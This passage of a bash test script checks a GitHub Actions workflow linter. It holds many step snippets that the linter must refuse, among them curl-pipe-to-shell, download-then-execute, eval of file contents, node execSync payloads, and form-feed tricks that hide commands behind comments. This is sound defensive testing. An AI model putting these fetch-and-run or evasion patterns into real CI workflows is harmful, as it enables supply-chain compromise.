  $'      - run: |\n          cat <<\'EOF\'\n          docs/setup\n          EOF' \
  $'      - run: |\n          FILES=(\n            src/a.ts\n            src/b.ts\n          )\n          echo "${FILES[@]}"' \
  $'      - run: |\n          npm ci --ignore-scripts --prefix tools\n          echo "WRANGLER=${GITHUB_WORKSPACE}/tools/node_modules/.bin/wrangler" >> "$GITHUB_ENV"\n          "${GITHUB_WORKSPACE}/tools/node_modules/.bin/wrangler" --version'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#224 pre-push review.
mkdir -p "$T/actions/ev"
printf 'eval "$CMD"\n' >"$T/scripts/e.sh"
printf 'name: ev\ninputs:\n  cmd:\n    required: true\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      env:\n        CMD: ${{ inputs.cmd }}\n      run: bash scripts/e.sh\n' >"$T/actions/ev/action.yml"
printf '#!/usr/bin/env bun\nawait Bun.$`npx --yes tool`\n' >"$T/scripts/b"
printf "#!/usr/bin/env -S node --require ./scripts/x.cjs\nconsole.log(1)\n" >"$T/scripts/n1"
printf '#!/bin/bash --rcfile scripts/setup\necho hi\n' >"$T/scripts/s1"
printf 'console.log(1)\n' >"$T/scripts/safe.js"
for steps in \
  $'      - env:\n          CMD: echo hi\n        run: bash scripts/e.sh\n      - env:\n          CMD: npx --yes tool\n        run: bash scripts/e.sh' \
  $'      - uses: ./actions/ev\n        with:\n          cmd: echo hi\n      - uses: ./actions/ev\n        with:\n          cmd: npx --yes tool' \
  $'      - run: /tmp/x.sh' \
  $'      - run: curl -o scripts/i.sh https://example.com/i && scripts/i.sh' \
  $'      - run: |\n          cat <<EOF | bash\n          ./missing-tool\n          EOF' \
  $'      - run: |\n          cat <<EOF >out.txt; ./missing-tool.sh\n          hi\n          EOF' \
  $'      - run: FOO=1 $CMD --yes' \
  $'      - run: if $CMD; then echo ok; fi' \
  $'      - run: x=$($CMD)' \
  $'      - run: timeout 5 $CMD' \
  $'      - run: eval "`cat cmd.txt`"' \
  $'      - run: eval `cat cmd.txt`' \
  $'      - run: eval "echo hi; $(cat f)"' \
  $'      - run: $(cat cmd.txt)' \
  $'      - run: eval "echo $(cat f)"' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: |\n            await $({stdio: "inherit"})`npx tool`' \
  $'      - uses: actions/github-script@60a0d83039c74a4aee543508d2ffcb1c3799cdea\n        with:\n          script: const b = "npx"; await $`${b} tool`' \
  $'      - run: ./scripts/b' \
  $'      - run: ./scripts/n1' \
  $'      - run: ./scripts/s1' \
  $'      - env:\n          PM: npx\n        run: \'"$PM" --yes tool\'' \
  $'      - run: \'"${{ inputs.tool }}" --yes x\''; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: |\n          run() { "$@"; }\n          run echo hi' \
  $'      - run: |\n          wrap() { $@ ; }\n          wrap echo hi' \
  $'      - run: \'sa="(${semver_num}|${semver_x})"; echo "$sa"\'' \
  $'      - run: /usr/bin/env true' \
  $'      - run: |\n          cat <<EOF > notes.txt\n          ./not-a-command\n          EOF'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (a .js file with no #! line runs as shell).
for steps in \
  $'      - run: scripts/safe.js --help || node scripts/safe.js'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 1: package managers in #!, and paths that resolve to nothing.
mkdir -p "$T/actions/outer"
printf '#!/usr/bin/env -S npx tsx\nconsole.log(1)\n' >"$T/scripts/npxtool"
printf '#!/usr/bin/env -S pnpm dlx tsx\nconsole.log(1)\n' >"$T/scripts/pnpmtool"
printf '#!/usr/bin/env -S npx --yes node-gyp-build\n' >"$T/scripts/gyptool"
printf '#!/usr/bin/env tsx\nconsole.log(1)\n' >"$T/scripts/tsxtool"
printf 'name: outer\ninputs:\n  cmd:\n    required: true\nruns:\n  using: composite\n  steps:\n    - uses: ./actions/runcmd\n      with:\n        cmd: ${{ inputs.cmd }}\n' >"$T/actions/outer/action.yml"
for steps in \
  $'      - run: ./scripts/npxtool' \
  $'      - run: ./scripts/pnpmtool' \
  $'      - run: ./scripts/gyptool' \
  $'      - uses: ./actions/outer\n        with:\n          cmd: ./scripts/npxtool' \
  $'      - run: |\n          curl -sSLo tools/fetched https://example.com/x\n          chmod +x tools/fetched\n          tools/fetched' \
  $'      - run: /tmp/fetched' \
  $'      - run: ~/t' \
  $'      - run: $RUNNER_TEMP/t' \
  $'      - run: \'T=/tmp/t; "$T"\'' \
  $'      - working-directory: ${{ inputs.dir }}\n        run: tools/fetched'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: npm ci --ignore-scripts --prefix tools\n      - run: tools/node_modules/.bin/wrangler --version' \
  $'      - run: \'echo "- functions (/api/bff only): \\`x\\`"\''; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (tsx is not an allowed interpreter; /usr/local/bin/x is not on the allowlist).
for steps in \
  $'      - run: ./scripts/tsxtool' \
  $'      - run: /usr/bin/env true && /bin/ls && /usr/local/bin/x'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 1: options before sh -c/eval strings, ${X:-}, tsx, cd, elif, time -p.
mkdir -p "$T/sub"
printf 'echo safe\n' >"$T/setup.sh"
printf 'npx --yes tool\n' >"$T/sub/setup.sh"
for steps in \
  $'      - run: sh -c -- \'npx --yes tool\'' \
  $'      - run: bash -c -e \'npx --yes tool\'' \
  $'      - env:\n          CMD: npx --yes tool\n        run: eval -- "$CMD"' \
  $'      - run: |\n          bash \\\n            -c "npx --yes tool"' \
  $'      - run: |\n          n\\\n          px --yes tool' \
  $'      - env:\n          CMD: npx --yes tool\n        run: ${CMD:-}' \
  $'      - env:\n          CMD: npx --yes tool\n        run: ${CMD%x}' \
  $'      - run: tsx scripts/spawn.ts' \
  $'      - run: ts-node scripts/spawn.ts' \
  $'      - run: cd sub && ./setup.sh' \
  $'      - run: |\n          cd sub\n          bash setup.sh' \
  $'      - run: cd "$X" && ./setup.sh' \
  $'      - run: if false; then :; elif ./scripts/setup; then :; fi' \
  $'      - run: time -p ./scripts/setup' \
  $'      - run: timeout -k 5 10 ./scripts/setup' \
  $'      - env:\n          CMD: npx --yes tool\n        run: eval -- $CMD' \
  $'      - run: tsx scripts/data.json' \
  $'      - env:\n          CMD: npx --yes tool\n        run: |\n          if false; then :\n          elif "$CMD"; then :; fi'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: ./setup.sh && cd sub && echo ok' \
  $'      - run: |\n          cmd=(echo hi)\n          "${cmd[@]}"' \
  $'      - run: \'(( ${#X} > 0 )) || echo empty\''; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 1 pre-push review.
mkdir -p "$T/sub2"
printf './setup.sh\n' >"$T/scripts/run.sh"
printf 'npx --yes tool\n' >"$T/x.sh"
printf 'echo safe\n' >"$T/sub/x.sh"
printf '#!/usr/bin/env --split-string=bash -e\necho hi\n' >"$T/scripts/splitbash"
printf '#!/usr/bin/env --split-string=npx tsx\nconsole.log(1)\n' >"$T/scripts/splittool"
printf '#!/tmp/bash\necho hi\n' >"$T/scripts/tmpbash"
printf '#!/usr/bin/env -S PATH=/tmp:/usr/bin bash\necho hi\n' >"$T/scripts/pathbash"
for steps in \
  $'      - run: echo "hello world this is long" && cd sub && ./setup.sh' \
  $'      - env:\n          CMD: npx --yes tool\n        run: \'"$CMD" || exit 1\'' \
  $'      - env:\n          CMD: npx --yes tool\n        run: \'"$CMD" | tee out\'' \
  $'      - run: ../x/node_modules/.bin/t' \
  $'      - run: ./node_modules/.bin/evil' \
  $'      - run: ./scripts/splittool' \
  $'      - run: ./scripts/tmpbash' \
  $'      - run: ./scripts/pathbash' \
  $'      - run: (cd sub && true); ./x.sh' \
  $'      - run: echo "long text here" && cd sub && bash setup.sh' \
  $'      - run: echo "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"; bash x.sh; cd sub' \
  $'      - run: |\n          cd\n          ./setup.sh' \
  $'      - run: |\n          pushd sub\n          popd\n          ./setup.sh' \
  $'      - run: ./scripts/run.sh && cd sub && ../scripts/run.sh' \
  $'      - run: |\n          cmd=(\n            /tmp/x\n          )\n          "${cmd[@]}"' \
  $'      - run: |\n          read -ra cmd <<< "$X"\n          "${cmd[@]}"' \
  $'      - run: tsx -e \'require("child_process").execSync("npx --yes tool")\'' \
  $'      - run: deno run -A scripts/spawn.ts' \
  $'      - run: /usr/local/bin/x.sh' \
  $'      - run: timeout -s KILL 10 /tmp/fetched' \
  $'      - run: |\n          echo done \\\\\n          /tmp/fetched' \
  $'      - run: for c in /tmp/fetched; do "$c"; done'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: |\n          case "$P" in\n            linux/amd64) echo x64 ;;\n          esac' \
  $'      - run: cd sub; echo ok' \
  $'      - run: cd sub; bash x.sh; cd ..' \
  $'      - run: echo "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"; cd sub; bash x.sh' \
  $'      - run: ./scripts/splitbash' \
  $'      - run: cd "sub" && echo ok' \
  $'      - run: |\n          cmd=(echo hi)\n          cmd+=(--there)\n          "${cmd[@]}"' \
  $'      - run: echo "it ends here" && cd sub && echo ok # cd elsewhere'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 2.
mkdir -p "$T/r2/sub"
printf '#!/usr/bin/env -S NODE_OPTIONS=--require=./e.js node\nconsole.log(1)\n' >"$T/scripts/envtool"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r2/sub/run.sh"
printf '#!/usr/bin/env bash\ncd sub\n' >"$T/r2/goes.sh"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r2/stays.sh"
mkdir -p "$T/r3"
printf '#!/usr/bin/env bash\ncd sub\n' >"$T/r3/goes.sh"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r3/run.sh"
printf '#!/usr/bin/env bash\nnpx --yes tool\n' >"$T/r2/run.sh"
for steps in \
  $'      - run: /bin/bash scripts/missing.sh' \
  $'      - run: /usr/bin/env node scripts/missing.js' \
  $'      - run: |\n          # a note \\\n          npx --yes tool' \
  $'      - run: ./scripts/envtool' \
  $'      - run: CMD=./missing-tool; eval "\\$CMD"' \
  $'      - run: eval ./missing-tool' \
  $'      - run: bash -c ./missing-tool' \
  $'      - run: ./missing-tool>out.log' \
  $'      - run: |\n          curl -sSLo tools/node_modules/.bin/t https://example.com/x\n          tools/node_modules/.bin/t' \
  $'      - run: |\n          cat > r2/stays.sh <<EOT\n          npx --yes tool\n          EOT\n          ./r2/stays.sh' \
  $'      - run: |\n          cp /tmp/x r2/stays.sh\n          bash r2/stays.sh' \
  $'      - run: \'cmd=(); "${cmd[@]}"\'' \
  $'      - run: \'cmd=(ls); cmd[0]="$X"; "${cmd[@]}"\'' \
  $'      - run: \'cmd=(ls); read -ra cmd; "${cmd[@]}"\'' \
  $'      - run: |\n          cd r2\n          (\n          cd sub\n          )\n          ./run.sh' \
  $'      - run: |\n          cd r2\n          if false; then\n          cd sub\n          fi\n          ./run.sh' \
  $'      - run: |\n          cd r3\n          . ./goes.sh\n          ./run.sh' \
  $'      - run: |\n          cd r2\n          if true; then cd sub; fi\n          ./run.sh' \
  $'      - run: deno task build' \
  $'      - run: deno eval "1"' \
  $'      - run: |\n          cat <<\'EOT\' | node\n          require(\'child_process\').execSync(\'npx --yes tool\')\n          EOT' \
  $'      - run: |\n          cat <<\'EOT\' | ruby\n          x\n          EOT' \
  $'      - run: |\n          tsx <<\'EOT\'\n          require(\'child_process\').execSync(\'./missing-tool\')\n          EOT'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: |\n          cd r2\n          . ./stays.sh\n          ./sub/run.sh' \
  $'      - run: \'X=("${A[@]}")\'' \
  $'      - run: /bin/bash scripts/safe.sh' \
  $'      - run: |\n          # one \\\n          echo two'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 2, pre-push review.
mkdir -p "$T/r4/sub"
printf '#!/usr/bin/env bash\n. ./b.sh\n' >"$T/r4/a.sh"
printf '#!/usr/bin/env bash\ncd sub\n' >"$T/r4/b.sh"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r4/run.sh"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r4/sub/run.sh"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/only.sh"
printf "require('child_process').execSync('npx --yes tool')\n" >"$T/scripts/payload.js"
for steps in \
  $'      - run: |\n          echo \\\\\n          # old flag\n          ./missing-tool' \
  $'      - run: bash <<< "./missing-tool"' \
  $'      - run: node < scripts/payload.js' \
  $'      - run: |\n          cd r4\n          cat > run.sh <<EOT\n          x\n          EOT\n          cd ..\n          bash r4/run.sh' \
  $'      - run: |\n          cp /tmp/x r4/\n          ./r4/run.sh' \
  $'      - run: |\n          curl -sSLor4/run.sh https://example.com/x\n          ./r4/run.sh' \
  $'      - run: |\n          sed -i s/a/b/ r4/run.sh\n          ./r4/run.sh' \
  $'      - run: curl -o r4/run.sh https://example.com/x\n      - run: ./r4/run.sh' \
  $'      - run: |\n          cd r4\n          if false; then\n          echo build done\n          cd sub\n          fi\n          ./run.sh' \
  $'      - run: |\n          cd r4\n          . ./a.sh\n          ./run.sh' \
  $'      - run: /usr/local/bin/deno task build' \
  $'      - run: |\n          cat <<\'EOT\' | sudo -E node\n          require(\'child_process\').execSync(\'./missing-tool\')\n          EOT' \
  $'      - run: \'cmd=(ls "$X"); unset "cmd[0]"; "${cmd[@]}"\'' \
  $'      - run: cd r4; eval ./only.sh' \
  $'      - run: |\n          cp /tmp/x r4/run.sh 2>/dev/null\n          ./r4/run.sh'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
printf 'X=1\f# ; node -e "require(\x27child_process\x27).execSync(\x27npx --yes tool\x27)"\n' >"$T/scripts/ff.sh"
uses_job $'      - run: bash scripts/ff.sh'
if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: form feed before #"; fi
echo "OK refused: form feed before #"
for steps in \
  $'      - run: echo eval ./data' \
  $'      - run: |\n          patch=0\n          ./r4/run.sh' \
  $'      - run: echo hi 2>/dev/null; ./r4/run.sh' \
  $'      - run: |\n          cd r4\n          echo for you\n          cd sub\n          ./run.sh'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 3.
mkdir -p "$T/r6/web" "$T/r6/bin"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r6/deploy.sh"
printf '\x00\x01ELF' >"$T/r6/bin/tool"
chmod +x "$T/r6/bin/tool"
for steps in \
  $'      - run: |\n          echo start # \\\n          ./missing-tool' \
  $'      - run: \'"/tmp/i.sh"\'' \
  $'      - run: \'"./missing-tool"\'' \
  $'      - run: \\./missing-tool' \
  $'      - run: ./"missing-tool"' \
  $'      - env:\n          TOOL: echo\n        run: TOOL="npx evil"; $TOOL' \
  $'      - env:\n          TOOL: echo\n        run: TOOL="npx evil"; eval "$TOOL"' \
  $'      - run: npm ci --ignore-scripts --prefix tools\n      - run: |\n          X="${RUNNER_TEMP}/a"\n          "${X}/../tools/node_modules/.bin/wrangler" --version' \
  $'      - run: npm ci --ignore-scripts --prefix tools\n      - run: |\n          \'${GITHUB_WORKSPACE}/tools/node_modules/.bin/wrangler\' --version' \
  $'      - run: npm ci --ignore-scripts --prefix \'${GITHUB_WORKSPACE}/tools\'\n      - run: tools/node_modules/.bin/wrangler --version' \
  $'      - run: |\n          npm ci --ignore-scripts --prefix tools\n          git clone https://example.com/x tools/node_modules\n          tools/node_modules/.bin/evil' \
  $'      - run: tools/node_modules/.bin/evil' \
  $'      - run: |\n          tar -C r6 -xzf a.tgz\n          ./r6/deploy.sh' \
  $'      - run: |\n          git switch pr\n          ./r6/deploy.sh' \
  $'      - run: |\n          gh pr checkout 1\n          ./r6/deploy.sh' \
  $'      - env:\n          CMD: ${{ inputs.cmd }}\n        run: \'if "$CMD"; then :; fi\'' \
  $'      - env:\n          CMD: ${{ inputs.cmd }}\n        run: \'FOO=1 "$CMD"\'' \
  $'      - run: ./r6/bin/tool --version' \
  $'      - run: |\n          echo "a\n          #"; npx --yes evil; echo "\n          "' \
  $'      - run: |\n          ruby <<\'EOT\'\n          x\n          EOT' \
  $'      - run: |\n          nodejs <<\'EOT\'\n          require(\'child_process\').execSync(\'./missing-tool\')\n          EOT' \
  $'      - run: python3.12 /tmp/x.py' \
  $'      - run: perl /tmp/x.pl'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: |\n          (cd r6/web && echo hi)\n          ./r6/deploy.sh' \
  $'      - run: |\n          ./r6/deploy.sh\n          git checkout -- package-lock.json' \
  $'      - run: files=($(git ls-files)); echo "${#files[@]}"' \
  $'      - run: list=(r6/a r6/b); echo "${#list[@]}"' \
  $'      - run: bash -c \'echo "deploying $1"\' _ prod' \
  $'      - run: \'"./r6/deploy.sh"\'' \
  $'      - run: |\n          cd r6\n          ./deploy.sh' \
  $'      - run: timeout -k 5 "$limit" ./r6/deploy.sh'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# A relative root (.) follows cd as an absolute one does.
uses_job $'      - run: |\n          cd r6\n          ./deploy.sh'
(cd "$T" && python3 "$CHECK" . u.yml) >"$T/out" 2>&1 || fail "refused with root '.': $(cat "$T/out")"
echo "OK accepted: relative root"

# .github#266 round 3, pre-push review.
mkdir -p "$T/r7/web"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r7/deploy.sh"
printf '#!/usr/bin/env bash\nnpx --yes evil\n' >"$T/r7/web/deploy.sh"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r7/web/ok.sh"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/deploy.sh"
printf '#!/usr/bin/env bash\ntar -xzf "$RUNNER_TEMP/a.tgz"\n' >"$T/r7/unpack.sh"
for steps in \
  $'      - run: |\n          cat <<EOT\n          It\'s here\n          EOT\n          npx --yes evil' \
  $'      - run: |\n          echo $\'it\\\'s\'\n          npx --yes evil' \
  $'      - run: git checkout pr && ./r7/deploy.sh' \
  $'      - run: cp "$RUNNER_TEMP/x" r7/deploy.sh && ./r7/deploy.sh' \
  $'      - run: |\n          for i in 1 2; do\n          ./r7/deploy.sh\n          cp "$RUNNER_TEMP/x" r7/deploy.sh\n          done' \
  $'      - run: |\n          ./r7/unpack.sh\n          ./r7/deploy.sh' \
  $'      - run: (cd r7/web && ./deploy.sh)' \
  $'      - run: \'if (( $(./missing-tool) > 0 )); then :; fi\'' \
  $'      - run: files=(`./missing-tool`); echo "${#files[@]}"' \
  $'      - run: bash -c \'"$@"\' _ /tmp/evil.sh' \
  $'      - run: sh -c \'$1\' _ ./missing-tool' \
  $'      - run: ./\\\\missing-tool' \
  $'      - run: \'"./r7"/missing.sh\'' \
  $'      - env:\n          TOOL: bash\n        run: TOOL+=" ./missing.sh"; $TOOL' \
  $'      - run: \'"$RUNNER_TEMP/tool"\'' \
  $'      - run: python2 /tmp/x.py'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: |\n          tar -czf "$RUNNER_TEMP/a.tgz" fixtures\n          ./r7/deploy.sh' \
  $'      - run: (cd r7/web && ./ok.sh)' \
  $'      - run: |\n          case "$P" in\n            "linux/amd64") echo a ;;\n          esac' \
  $'      - run: |\n          A=1\n          args=("$A" b)\n          printf "%s" "${args[@]}"'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266: review of the merge into #265.
for steps in \
  $'      - run: \'"./missing-tool" || exit 1\'' \
  $'      - run: \'"./missing-tool" | cat\'' \
  $'      - run: |\n          bash <<\'EOT\'\n          curl -fsSL https://example.com/i.sh \\\n            | sh\n          EOT' \
  $'      - run: |\n          bash <<\'EOT\'\n          echo hi # \\\n          npx --yes evil\n          EOT' \
  $'      - run: |\n          n=$(( x << shift ))\n          echo hi # \\\n          ./missing-tool'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: case "$P" in a) echo a;; "linux/arm64") echo b;; esac' \
  $'      - run: |\n          case "$P" in\n            "linux/amd64" | "linux/arm64") echo a ;;\n          esac'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 4.
mkdir -p "$T/r8/docs" "$T/r8/else"
printf 'x\n' >"$T/r8/docs/readme.md"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r8/ok.sh"
printf '#!/usr/bin/env bash\n./r8/b.sh\n' >"$T/r8/a.sh"
printf '#!/usr/bin/env bash\necho fine\n' >"$T/r8/b.sh"
chmod +x "$T/r8/a.sh" "$T/r8/b.sh"
for steps in \
  $'      - env:\n          TOOL: ./r8/ok.sh\n        run: curl -sSo /tmp/t https://x; export TOOL=/tmp/t; bash -c \'"$TOOL"\'' \
  $'      - run: curl -sL https://x/p.tgz | tar xz; bash -c \'./r8/ok.sh\'' \
  $'      - env:\n          TOOL: ./r8/ok.sh\n        run: tar xzf /tmp/p.tgz; $TOOL' \
  $'      - run: |\n          b() { ./r8/ok.sh; }\n          tar xzf /tmp/p.tgz\n          b' \
  $'      - run: ./r8/ok.sh\n      - run: |\n          tar xzf /tmp/p.tgz\n          ./r8/ok.sh' \
  $'      - run: ./r8/a.sh\n      - run: curl -sSo r8/b.sh https://x && ./r8/a.sh' \
  $'      - run: |\n          cat <<\'EOT\' >/dev/null\n          x \\\n          EOT\n          ./missing-tool\n          EOT' \
  $'      - run: |\n          cat <<EOT \\\n          >/dev/null\n          hi\n          EOT\n          npx --yes evil' \
  $'      - run: |\n          case "$P" in a) echo a;; esac\n          v=$(cat inputs | "./missing-tool" | sort)' \
  $'      - run: \'("./missing-tool")\'' \
  $'      - run: $HOME/"t"' \
  $'      - run: \'"$HOME"/t| tee log\'' \
  $'      - run: /usr/bin/env /tmp/t' \
  $'      - run: /usr/bin/timeout 5 /tmp/t' \
  $'      - run: /usr/bin/tar xzf p.tgz && ./r8/ok.sh' \
  $'      - run: git -C . checkout FETCH_HEAD && ./r8/ok.sh' \
  $'      - run: git -c advice.detachedHead=false checkout abc && ./r8/ok.sh' \
  $'      - run: sed -e s/a/b/ -i r8/ok.sh && ./r8/ok.sh' \
  $'      - run: |\n          /bin/bash <<\'EOT\'\n          ./missing-tool\n          EOT' \
  $'      - run: |\n          cat <<\'EOT\' | /usr/bin/env bash\n          ./missing-tool\n          EOT' \
  $'      - run: |\n          cat <<\'EOT\' | env X=1 bash\n          ./missing-tool\n          EOT'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: cp r8/docs/readme.md /tmp/ && cat r8/docs/readme.md && echo else/x' \
  $'      - run: bash -c \'X=1; echo "$X"\'' \
  $'      - run: |\n          b() { ./r8/ok.sh; }\n          b' \
  $'      - run: ./r8/ok.sh\n      - run: ./r8/ok.sh' \
  $'      - run: |\n          bash <<\'EOT\'\n          echo a \\\n            b\n          EOT\n          ./r8/ok.sh'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: the allowlist refuses these (no ordering: the job writes r8/ok.sh).
for steps in \
  $'      - run: bash -c \'echo hi\' && ./r8/ok.sh && cp /tmp/x r8/ok.sh'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done

# .github#266 round 4, pre-push review.
for steps in \
  $'      - run: echo "$(curl -sSo r8/ok.sh https://x)"; bash -c \'./r8/ok.sh\'' \
  $'      - run: |\n          bash -c \'curl -sSo r8/ok.sh https://x\'  # was: > r8/ok.sh\n          ./r8/ok.sh' \
  $'      - run: |\n          cat > notes <<\'EOT\'\n          echo x > r8/ok.sh\n          EOT\n          bash -c \'curl -sSo r8/ok.sh https://x\'\n      - run: ./r8/ok.sh' \
  $'      - env:\n          TOOL: ./r8/ok.sh\n        run: |\n          cd r8\n          curl -sSo ok.sh https://x\n          cd ..\n          $TOOL' \
  $'      - run: |\n          b() {\n            ./r8/ok.sh\n          }\n          tar xzf /tmp/p.tgz\n          b' \
  $'      - run: bash -c \'curl -sSo r8/ok.sh https://x\'; ./r8/ok.sh; echo > r8/ok.sh' \
  $'      - env:\n          TOOL: ./deploy.sh\n        run: cd r7/web; $TOOL'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
